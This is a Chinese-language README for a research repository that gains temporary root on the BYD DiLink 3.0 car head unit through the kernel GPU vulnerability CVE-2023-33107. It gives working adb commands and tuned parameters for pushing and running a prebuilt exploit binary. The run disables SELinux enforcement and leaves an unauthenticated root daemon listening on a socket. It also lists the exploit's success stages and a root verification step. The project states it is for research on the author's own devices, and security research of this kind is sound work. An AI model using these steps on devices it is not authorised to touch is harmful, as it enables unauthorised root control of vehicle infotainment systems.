# BYD DiLink 3.0（15 控制器）Temp Root 研究与最终实践

对 BYD DiLink 3.0 车机（15 控制器，QCM6125 / `trinket`，Android 10 / SDK 29，内核 `4.14.117-perf` `2024-08-07` 构建）进行 temp root 研究的仓库。

> 本文仅记录**最终已验证成功**的实践方案（KGSL CVE-2023-33107）。此前未打通的路线、失败配置与历史研究过程已统一归档至 [`docs/FAILED_ROUTES.md`](docs/FAILED_ROUTES.md)（仓库内所有历史源码与文档均完整保留）。

---

## 最终状态（2026-12-24 已验证）

| 项 | 结果 |
|---|---|
| 最终路线 | **KGSL CVE-2023-33107**（纯内存临时态） |
| 验证固件 | `4.14.117-perf` `#1 SMP PREEMPT Wed Aug 7 06:05:29 CST 2024`（`_b` 槽，`orange`） |
| 产物 | `kgsl33107/kgsl_root_15ctrl` |
| 验收输出 | `uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0`，SELinux `Permissive` |
| 分区修改 | 无（不写 `boot` / `recovery` / `vbmeta` / `misc` / `super` / `userdata`） |
| 持久性 | 重启即恢复（`kgsl_rootd` 消失，SELinux 恢复 Enforcing） |

---

## 最终实践步骤

### 1. 确认固件版本与可选只读探测

```sh
adb connect <device-ip>:5555
adb shell 'uname -v; getprop ro.build.fingerprint; getprop ro.boot.slot_suffix'
```

可选执行只读 KGSL 探测（期望 `drv=3.14 dev=3.1`、`probe_done failures=0`）：

```sh
adb push kgsl33107/kgsl_probe /data/local/tmp/kgsl_probe
adb shell chmod 755 /data/local/tmp/kgsl_probe
adb shell /data/local/tmp/kgsl_probe
```

### 2. 推送并运行

```sh
adb push kgsl33107/kgsl_root_15ctrl /data/local/tmp/kgsl_root_15ctrl
adb shell chmod 755 /data/local/tmp/kgsl_root_15ctrl
adb shell 'KGSL_PREPRESS_MB=2048 KGSL_PRESSURE_MB=0 KGSL_SELINUX_MODE=page /data/local/tmp/kgsl_root_15ctrl 20 10'
```

关键成功标志：

`RACE_WON` → `TASK_FOUND` → `KASLR_LEAK` → `INIT_CRED_SWITCH_CONFIRMED` → `ROOT_STAGE uid_result=0` → `KERNEL_PHYS_BASE_FOUND base=0x40080000` → `SELINUX_ENFORCING_WRITE ... value_after=0` → `SELINUX_PERMISSIVE_CONFIRMED` → `ROOT_DAEMON_READY`。

### 3. 验收与使用

```sh
adb shell '/data/local/tmp/kgsl_root_15ctrl su -c id'
adb shell getenforce
```

预期输出：

```text
uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
Permissive
```

---

## 关键使用边界

1. **纯内存临时态**：重启后 `kgsl_rootd` 消失、SELinux 恢复 Enforcing，`/data/local/tmp/` 下的二进制会保留。
2. **高负载现象**：运行期间持有 2GB `MADV_DONTFORK` 预压力并创建约 16000 个子进程，车机短时明显变慢，属正常现象。
3. **重跑前先重启**：旧 `kgsl_rootd` 仍占用抽象 socket 或负载过高时，先重启车机再运行。
4. **用完及时重启**：抽象 socket 无鉴权且 SELinux 为 Permissive，仅限自有设备受控研究，结束后重启恢复。
5. **不写分区**：本方案不涉及任何分区写入，也不要重锁 bootloader。

---

## 仓库结构

```text
kgsl33107/
  kgsl_root_15ctrl.c     15 控制器移植源码（仅替换符号常量与 KERNEL_PHYS_TEXT）
  kgsl_root_15ctrl       NDK r29 静态编译产物（aarch64-linux-android29-clang）
  kgsl_probe.c / kgsl_probe  目标无关的只读 KGSL 探测工具
  run_15ctrl_1.txt       2026-12-24 真机成功完整运行日志
  verify_success.txt     真机验收输出

docs/
  KGSL_CVE-2023-33107.md 15 控制器移植、静态核验、符号对照与真机验证报告
  FAILED_ROUTES.md       未打通路线、失败配置与踩坑归档
  PROGRESS.md            完整研究记录（含 §27 KGSL 进展及 §24 QEMU 手册）
  STATIC_AUDIT.md        历史研究静态审计（已归档）
  STAMPING_ANALYSIS.md   历史研究栈占位分析（已归档）
  README_PORT.md         历史研究移植说明（已归档）
  README_P2B.md          历史研究 leak-only 说明（已归档）
  STATUS.md              历史研究过程状态（已归档）
  lsprivilege-analysis.md 历史研究 LSPrivilege 调研（已归档）

exploit/ / probe/ / qemu/ / autotest/
  历史研究保留的源码、探针、QEMU 环境与自动化脚本
```

---

## 免责声明

本项目仅用于作者自有设备的兼容性/安全研究，目的是理解车机系统的提权面并推动修复。请勿用于未授权设备。研究过程可能导致内核 panic、设备重启，风险自负。

---

## 致谢与许可

- CVE-2023-33107 上游实现与移植参考：[TaTrap/Pixel4XL_GPU_TempRoot](https://github.com/TaTrap/Pixel4XL_GPU_TempRoot)、[hesenrun/byd-13-temp-root-research](https://github.com/hesenrun/byd-13-temp-root-research)
- 历史研究参考：[NebuSec CyberMeowfia](https://nebusec.ai/research/ionstack-part-3/)、[yijiacloud/GhostLock-OPPO-PCKM00](https://github.com/yijiacloud/GhostLock-OPPO-PCKM00)（Apache-2.0）、[NothingFumo/ghostlock-aresin](https://github.com/NothingFumo/ghostlock-aresin)、[cyberbalsa/GhostLock-NVIDIA-Shield-9.2.4](https://github.com/cyberbalsa/GhostLock-NVIDIA-Shield-9.2.4)

详见 [`NOTICE`](NOTICE) 与 [`LICENSE`](LICENSE)（Apache-2.0）。
